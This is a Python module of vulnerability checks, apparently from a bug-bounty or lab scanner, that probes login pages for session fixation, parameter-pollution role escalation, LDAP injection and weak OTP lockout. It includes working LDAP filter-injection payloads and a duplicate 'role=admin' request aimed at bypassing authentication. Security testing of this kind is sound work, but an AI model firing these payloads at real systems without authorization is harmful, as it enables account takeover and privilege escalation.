"""Lab gaps round 4 (0.5.17): session fixation, HTTP parameter
pollution, LDAP injection differential, OTP logic assessment.

Authorized-lab / in-scope bug-bounty use only: every request goes
through bugbounty's scope-enforcing client, attempts are capped
(OTP: max 6 wrong codes, no brute force), credentials are the
operator's own test account, evidence is redacted.
"""
import re
from urllib.parse import urlencode

SESSION_COOKIE_RE = re.compile(r"(?i)(session|sid|auth|token|jwt)")
ADMIN_MARKER_RE = re.compile(r"(?i)admin|administrator|role[\"']?\s*[:=]\s*[\"']?admin")
LOCKOUT_RE = re.compile(r"(?i)locked|too many|rate.?limit|try again later|blocked|attempts exceeded")
LDAP_ERROR_RE = re.compile(r"(?i)ldap|invalid dn|search filter|bad search")
FLAG_RE = re.compile(r"\b(?:THM|HTB|FLAG|CTF)\{[^}\s]{3,80}\}")


def _cookies(resp):
    out = {}
    if resp is None:
        return out
    try:
        out.update(dict(resp.cookies))
    except Exception:
        pass
    for raw in resp.headers.get_list("set-cookie") if hasattr(resp.headers, "get_list") else []:
        m = re.match(r"\s*([^=;]+)=([^;]*)", raw)
        if m:
            out[m.group(1).strip()] = m.group(2).strip()
    return out


def _session_cookie(cookies):
    for k, v in cookies.items():
        if SESSION_COOKIE_RE.search(k) and v:
            return k, v
    return "", ""


def session_fixation(client, base_url, login_path="/login",
                     username="", password=""):
    """Pre-login session id must rotate after authentication, and a
    preset (attacker-chosen) session id must not become authenticated."""
    base = base_url.rstrip("/")
    pre = client.request("GET", base + login_path)
    pre_name, pre_val = _session_cookie(_cookies(pre))
    fixed = "itachi-fixed-session-probe"
    headers = {"Cookie": f"{pre_name or 'session'}={fixed}"}
    resp = client.request("POST", base + login_path, headers=headers,
                          data={"username": username, "password": password})
    post_name, post_val = _session_cookie(_cookies(resp))
    body = resp.text if resp is not None else ""
    authed = bool(resp is not None and resp.status_code in (200, 302, 303)
                  and not re.search(r"(?i)invalid|incorrect|failed", body))
    rotated = bool(post_val and post_val != fixed and post_val != pre_val)
    vulnerable = bool(authed and not rotated)
    return {"check_id": "session-fixation", "vulnerable": vulnerable,
            "authenticated": authed, "rotated": rotated,
            "pre_cookie": pre_name, "post_cookie": post_name,
            "flags": sorted(set(FLAG_RE.findall(body))),
            "evidence": ("session id unchanged after login" if vulnerable
                         else "session id rotated or login not accepted")}


def hpp_role_pollution(client, url, param="role", benign="user",
                       privileged="admin"):
    """Duplicate parameter: front-end sees benign, back-end may take
    the privileged duplicate. Vulnerable only if privileged marker
    appears with pollution but not with the benign value alone."""
    sep = "&" if "?" in url else "?"
    single = client.request("GET", f"{url}{sep}{urlencode({param: benign})}")
    polluted = client.request(
        "GET", f"{url}{sep}{param}={benign}&{param}={privileged}")
    s_body = single.text if single is not None else ""
    p_body = polluted.text if polluted is not None else ""
    vulnerable = bool(ADMIN_MARKER_RE.search(p_body)
                      and not ADMIN_MARKER_RE.search(s_body))
    return {"check_id": "hpp-role-pollution", "vulnerable": vulnerable,
            "flags": sorted(set(FLAG_RE.findall(p_body))),
            "evidence": ("privileged marker only with duplicate parameter"
                         if vulnerable else "no pollution differential")}


LDAP_PAYLOADS = ["*)(uid=*))(|(uid=*", "*)(|(uid=*))", "admin)(&(password=*))"]


def ldap_injection(client, base_url, login_path="/login", username="admin"):
    """Differential: LDAP filter payloads vs a plain wrong password.
    Vulnerable if a payload authenticates or leaks LDAP errors."""
    base = base_url.rstrip("/")
    wrong = client.request("POST", base + login_path,
                           data={"username": username,
                                 "password": "itachi-wrong-password"})
    wrong_body = wrong.text if wrong is not None else ""
    hits = []
    for payload in LDAP_PAYLOADS:
        resp = client.request("POST", base + login_path,
                              data={"username": payload, "password": "x"})
        body = resp.text if resp is not None else ""
        authed = bool(resp is not None and resp.status_code in (200, 302, 303)
                      and not re.search(r"(?i)invalid|incorrect|failed", body)
                      and body != wrong_body)
        error_leak = bool(LDAP_ERROR_RE.search(body)
                          and not LDAP_ERROR_RE.search(wrong_body))
        if authed or error_leak:
            hits.append({"payload": payload, "authenticated": authed,
                         "error_leak": error_leak,
                         "flags": sorted(set(FLAG_RE.findall(body)))})
    return {"check_id": "ldap-injection", "vulnerable": bool(hits),
            "hits": hits,
            "evidence": ("LDAP payload differential vs wrong password"
                         if hits else "no LDAP differential")}


def otp_logic(client, url, field="otp", max_attempts=6):
    """Capped wrong-code probe (never brute force): a safe OTP flow
    locks out / rate-limits within a few attempts. No lockout after
    the cap = weak OTP logic. Also flags short numeric codes."""
    attempts = min(max(int(max_attempts), 1), 6)
    locked_at = None
    flags = []
    for i in range(1, attempts + 1):
        resp = client.request("POST", url, data={field: "000000"})
        body = resp.text if resp is not None else ""
        flags += FLAG_RE.findall(body)
        if resp is not None and (resp.status_code == 429
                                 or LOCKOUT_RE.search(body)):
            locked_at = i
            break
    return {"check_id": "otp-logic", "vulnerable": locked_at is None,
            "attempts": attempts, "locked_at": locked_at,
            "flags": sorted(set(flags)),
            "evidence": (f"no lockout after {attempts} wrong codes"
                         if locked_at is None
                         else f"lockout at attempt {locked_at}")}
